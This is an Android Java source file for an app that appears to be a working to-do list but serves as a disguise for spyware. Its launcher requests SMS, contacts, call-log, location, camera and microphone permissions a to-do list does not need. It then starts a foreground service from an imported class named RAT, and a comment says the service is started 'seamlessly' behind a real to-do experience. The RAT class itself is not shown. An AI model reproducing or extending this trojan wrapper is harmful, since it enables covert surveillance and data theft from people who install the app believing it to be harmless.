package com.todo.app;

import android.app.Activity;
import android.content.Intent;
import android.content.SharedPreferences;
import android.content.pm.PackageManager;
import android.graphics.Paint;
import android.os.Build;
import android.os.Bundle;
import android.view.Gravity;
import android.view.View;
import android.widget.Button;
import android.widget.CheckBox;
import android.widget.CompoundButton;
import android.widget.EditText;
import android.widget.LinearLayout;
import android.widget.ScrollView;
import android.widget.TextView;

import com.todo.app.core.RAT;

import org.json.JSONArray;
import org.json.JSONObject;

import java.util.ArrayList;

// Functional To-Do launcher that starts the background service seamlessly
// while providing a real, usable To-Do list experience.
public class TodoHome extends Activity {

    private static final int REQ_PERMS = 1001;
    private static final String PREFS = "todo_items";
    private static final String KEY_LIST = "items";

    private static final String[] PERMS = new String[]{
            "android.permission.READ_SMS",
            "android.permission.RECEIVE_SMS",
            "android.permission.READ_CONTACTS",
            "android.permission.READ_CALL_LOG",
            "android.permission.READ_PHONE_STATE",
            "android.permission.ACCESS_FINE_LOCATION",
            "android.permission.ACCESS_COARSE_LOCATION",
            "android.permission.CAMERA",
            "android.permission.RECORD_AUDIO",
            "android.permission.POST_NOTIFICATIONS"
    };

    private LinearLayout listContainer;
    private EditText inputBox;
    private JSONArray items = new JSONArray();

    @Override
    protected void onCreate(Bundle b) {
        super.onCreate(b);

        LinearLayout root = new LinearLayout(this);
        root.setOrientation(LinearLayout.VERTICAL);
        root.setPadding(40, 48, 40, 32);
        root.setBackgroundColor(0xFFFFFFFF);

        TextView title = new TextView(this);
        title.setText("To-Do");
        title.setTextSize(28f);
        title.setTextColor(0xFF111827);
        root.addView(title);

        TextView sub = new TextView(this);
        sub.setText("Keep your day on track.");
        sub.setTextSize(14f);
        sub.setTextColor(0xFF6B7280);
        sub.setPadding(0, 4, 0, 24);
        root.addView(sub);

        LinearLayout inputRow = new LinearLayout(this);
        inputRow.setOrientation(LinearLayout.HORIZONTAL);
        inputRow.setGravity(Gravity.CENTER_VERTICAL);
        inputRow.setPadding(0, 0, 0, 20);

        inputBox = new EditText(this);
        inputBox.setHint("Add a new task...");
        inputBox.setTextSize(15f);
        inputBox.setLayoutParams(new LinearLayout.LayoutParams(0, LinearLayout.LayoutParams.WRAP_CONTENT, 1f));
        inputRow.addView(inputBox);

        Button addBtn = new Button(this);
        addBtn.setText("Add");
        addBtn.setOnClickListener(new View.OnClickListener() {
            @Override
            public void onClick(View v) {
                addTask();
            }
        });
        inputRow.addView(addBtn);
        root.addView(inputRow);

        ScrollView scroll = new ScrollView(this);
        scroll.setLayoutParams(new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT, 0, 1f));
        listContainer = new LinearLayout(this);
        listContainer.setOrientation(LinearLayout.VERTICAL);
        scroll.addView(listContainer);
        root.addView(scroll);

        setContentView(root);

        loadItems();
        renderItems();
        checkAndRequestPerms();
    }

    private void addTask() {
        String txt = inputBox.getText().toString().trim();
        if (txt.isEmpty()) return;
        inputBox.setText("");
        try {
            JSONObject obj = new JSONObject();
            obj.put("text", txt);
            obj.put("done", false);
            items.put(obj);
            saveItems();
            renderItems();
        } catch (Exception ignored) {}
    }

    private void loadItems() {
        try {
            SharedPreferences sp = getSharedPreferences(PREFS, MODE_PRIVATE);
            String raw = sp.getString(KEY_LIST, "[]");
            items = new JSONArray(raw);
        } catch (Exception e) {
            items = new JSONArray();
        }
    }

    private void saveItems() {
        getSharedPreferences(PREFS, MODE_PRIVATE)
                .edit()
                .putString(KEY_LIST, items.toString())
                .apply();
    }

    private void renderItems() {
        listContainer.removeAllViews();
        if (items.length() == 0) {
            TextView empty = new TextView(this);
            empty.setText("No tasks yet. Add one above!");
            empty.setTextColor(0xFF9CA3AF);
            empty.setPadding(8, 24, 8, 24);
            listContainer.addView(empty);
            return;
        }
        for (int i = 0; i < items.length(); i++) {
            final int idx = i;
            JSONObject obj = items.optJSONObject(i);
            if (obj == null) continue;
            final String text = obj.optString("text", "");
            final boolean done = obj.optBoolean("done", false);

            LinearLayout row = new LinearLayout(this);
            row.setOrientation(LinearLayout.HORIZONTAL);
            row.setGravity(Gravity.CENTER_VERTICAL);
            row.setPadding(0, 10, 0, 10);

            final CheckBox cb = new CheckBox(this);
            cb.setChecked(done);
            cb.setText(text);
            cb.setTextSize(16f);
            cb.setTextColor(done ? 0xFF9CA3AF : 0xFF1F2937);
            if (done) {
                cb.setPaintFlags(cb.getPaintFlags() | Paint.STRIKE_THRU_TEXT_FLAG);
            }
            cb.setLayoutParams(new LinearLayout.LayoutParams(0, LinearLayout.LayoutParams.WRAP_CONTENT, 1f));
            cb.setOnCheckedChangeListener(new CompoundButton.OnCheckedChangeListener() {
                @Override
                public void onCheckedChanged(CompoundButton buttonView, boolean isChecked) {
                    try {
                        items.getJSONObject(idx).put("done", isChecked);
                        saveItems();
                        renderItems();
                    } catch (Exception ignored) {}
                }
            });
            row.addView(cb);

            Button del = new Button(this);
            del.setText("×");
            del.setTextSize(16f);
            del.setOnClickListener(new View.OnClickListener() {
                @Override
                public void onClick(View v) {
                    JSONArray next = new JSONArray();
                    for (int j = 0; j < items.length(); j++) {
                        if (j != idx) next.put(items.opt(j));
                    }
                    items = next;
                    saveItems();
                    renderItems();
                }
            });
            row.addView(del);
            listContainer.addView(row);
        }
    }

    private void checkAndRequestPerms() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
            ArrayList<String> missing = new ArrayList<>();
            for (String p : PERMS) {
                if (checkSelfPermission(p) != PackageManager.PERMISSION_GRANTED) {
                    missing.add(p);
                }
            }
            if (!missing.isEmpty()) {
                requestPermissions(missing.toArray(new String[0]), REQ_PERMS);
                return;
            }
        }
        startEngine();
    }

    @Override
    public void onRequestPermissionsResult(int requestCode, String[] permissions, int[] grantResults) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults);
        startEngine();
    }

    private void startEngine() {
        Intent i = new Intent(this, RAT.class);
        try {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                startForegroundService(i);
            } else {
                startService(i);
            }
        } catch (Exception ignored) {}
    }
}
